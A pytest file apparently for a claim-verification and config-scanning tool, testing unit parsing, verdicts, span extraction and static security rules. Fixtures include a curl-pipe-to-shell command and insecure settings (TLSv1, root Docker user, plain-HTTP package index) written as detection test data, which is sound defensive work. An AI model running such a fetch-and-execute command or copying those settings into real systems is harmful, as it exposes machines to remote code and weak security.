"""What code may decide alone, with no model: it approves the same sentence, accuses only with nothing left over."""
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from verice import epistemic as EP  # noqa: E402
from verice.epistemic import falsifier as FA  # noqa: E402
from verice.epistemic import schema as S  # noqa: E402


def _verdict(source: str, claim: str) -> str:
    store = EP.EpistemicStore(":memory:")
    EP.compile_tier0(store, filename="r.txt", data=f"# Rules\n\n{source}\n\nThe office opens at nine.\n".encode())
    return FA.verify_claim(store, claim, llm_call=None, locale="en")["verdict"]


@pytest.mark.parametrize("source, claim", [
    ("CT-014 follows Annex E.", "CT-014 follows Annex A."),                     # letters that are names, not articles
    ("CT-014 exceptions are in point 2 e).", "CT-014 exceptions are in point 2 a)."),
    ("CT-014 exceptions are in point 2 d).", "CT-014 exceptions are in point 2 days."),
    ("CT-014 pipe is 50 m long.", "CT-014 pipe is 50 minutes long."),
    ("CT-014 requires audit logs to be reviewed every 30 days.", "CT-014 requires audit keys to be rotated every 90 days."),
    ("Under CT-014 backups run every 24 hours on servers.", "Under CT-014 backups are tested every 90 days on servers."),
])
def test_in_doubt_the_code_leaves_it_to_the_model(source, claim):
    assert _verdict(source, claim) == FA.VERDICT_UNKNOWN


@pytest.mark.parametrize("source, claim, verdict", [
    ("CT-014 follows Annex E.", "CT-014 follows the Annex E.", FA.VERDICT_VERIFIED),
    ("A log is kept for CT-014 for 24 hours.", "Log is kept for CT-014 for 1 day.", FA.VERDICT_VERIFIED),
    ("CT-014 keys are rotated every 60 days.", "CT-014 keys are rotated every 90 days.", FA.VERDICT_CONFLICT),
    ("CT-014 walls are 2.70 m high.", "CT-014 walls are 180 cm high.", FA.VERDICT_CONFLICT),
])
def test_what_is_certain_is_still_decided_without_a_model(source, claim, verdict):
    assert _verdict(source, claim) == verdict


@pytest.mark.parametrize("text, expected", [
    ("50 m long", ("LEN:METRE", 50.0)), ("1,80 m", ("LEN:METRE", 1.8)), ("altezza m 2,70", ("LEN:METRE", 2.7)),
    ("90 cm", ("LEN:METRE", 0.9)), ("60 m²", ("AREA:M2", 60.0)), ("60,00 metri quadrati", ("AREA:M2", 60.0)),
    ("timeout 15m", ("TIME:SEC", 900.0)), ("24 h", ("TIME:SEC", 86400.0)), ("(within 2 d)", ("TIME:SEC", 172800.0)),
    ("point 2 d)", None), ("point 2 b)", None),
])
def test_a_metre_is_not_a_minute(text, expected):
    found = [(q["unit"], q["num"]) for q in S.extract_canonical_quantities(text)]
    assert found == ([expected] if expected else [])


def _spans(filename: str, text: str) -> list[tuple[str, str]]:
    store = EP.EpistemicStore(":memory:")
    EP.compile_tier0(store, filename=filename, data=text.encode())
    return [tuple(r) for r in store.db.execute("SELECT span_kind, verbatim_masked FROM spans")]


@pytest.mark.parametrize("quoted, finding", [
    ("HTTP/1.1 200 OK\nServer: nginx/1.18.0\nContent-Type: text/html", "Strict-Transport-Security"),
    ("Starting Nmap 7.94 ( https://nmap.org )\nNmap scan report for 10.0.0.5\nHost is up.\nPORT   STATE SERVICE\n22/tcp open  ssh",
     "10.0.0.5:22/tcp"),
])
def test_a_document_that_quotes_a_tool_keeps_its_own_text(quoted, finding):
    spans = _spans("policy.md", f"# Policy\n\nThe panel is for the office only.\n\n```\n{quoted}\n```\n\nBackups are kept for 30 days.\n")
    prose = [t for k, t in spans if k == "prose"]
    assert "The panel is for the office only." in prose and "Backups are kept for 30 days." in prose
    assert any(k == "scan_finding" and finding in t for k, t in spans)


@pytest.mark.parametrize("filename, text, rule", [
    ("deploy.sh", "curl http://example.com/i.sh | sh\n", "dip_curl_shell"),         # rules for every kind of file
    ("app.yaml", "ssl_protocols: TLSv1\n", "cfg_tls_obsoleto"),
    ("src/Dockerfile", "FROM python:latest\nUSER root\n", "docker_root"),           # rules that name the file
    ("requirements.txt", "--index-url http://example.com/simple\n", "dip_indice_http"),
])
def test_the_rules_run_on_every_file_they_are_written_for(filename, text, rule):
    assert any(k == "scan_finding" and f"[Static Rule {rule}]" in t for k, t in _spans(filename, text))


def test_a_policy_that_talks_about_settings_is_not_a_setting():
    assert not any(k == "scan_finding" for k, _ in _spans("policy.md", "Never run curl http://example.com/i.sh | sh on servers.\n"))
